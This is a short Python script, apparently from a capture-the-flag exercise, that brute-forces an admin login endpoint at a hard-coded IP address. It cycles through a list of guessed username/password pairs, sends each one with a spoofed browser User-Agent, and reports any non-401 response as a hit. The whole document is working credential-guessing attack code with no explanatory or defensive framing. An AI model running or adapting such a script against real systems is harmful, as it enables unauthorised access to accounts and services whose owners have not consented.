import urllib.request, urllib.parse, urllib.error, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
pairs=[
("admin","admin"),("admin","password"),("admin","admin123"),("admin","lumora"),("admin","lumora123"),
("admin","lumora.market"),("admin","bypassctf"),("admin","devjr"),("admin","staff"),("admin","secret"),
("admin","changeme"),("admin","letmein"),("admin","750"),("admin","bond750"),("admin","just_a_decoy_env_keep_digging"),
("admin","keep_digging"),("admin","production"),("admin","86400"),("admin","lumora-ledger-v1"),
("staff","staff"),("staff","lumora"),("staff","lumora123"),("staff","password"),("staff","bypassctf"),("staff","devjr"),
("lumora","lumora"),("lumora","lumora123"),("devjr","devjr"),("ops","ops"),("team","team"),("help","help"),
("admin@lumora.market","lumora"),("staff@lumora.market","staff"),
]
for u,p in pairs:
    data=urllib.parse.urlencode({"user":u,"pass":p}).encode()
    r=urllib.request.Request(B+"/api/admin/login", data=data, headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp: body=resp.read().decode(); code=resp.status
    except urllib.error.HTTPError as e: body=e.read().decode(); code=e.code
    except Exception as e: print(u,p,"ERR",str(e)[:40]); continue
    if code!=401:
        print("HIT", u, p, code, body[:200], flush=True)
    else:
        print("401", u, p, flush=True)
print("done")
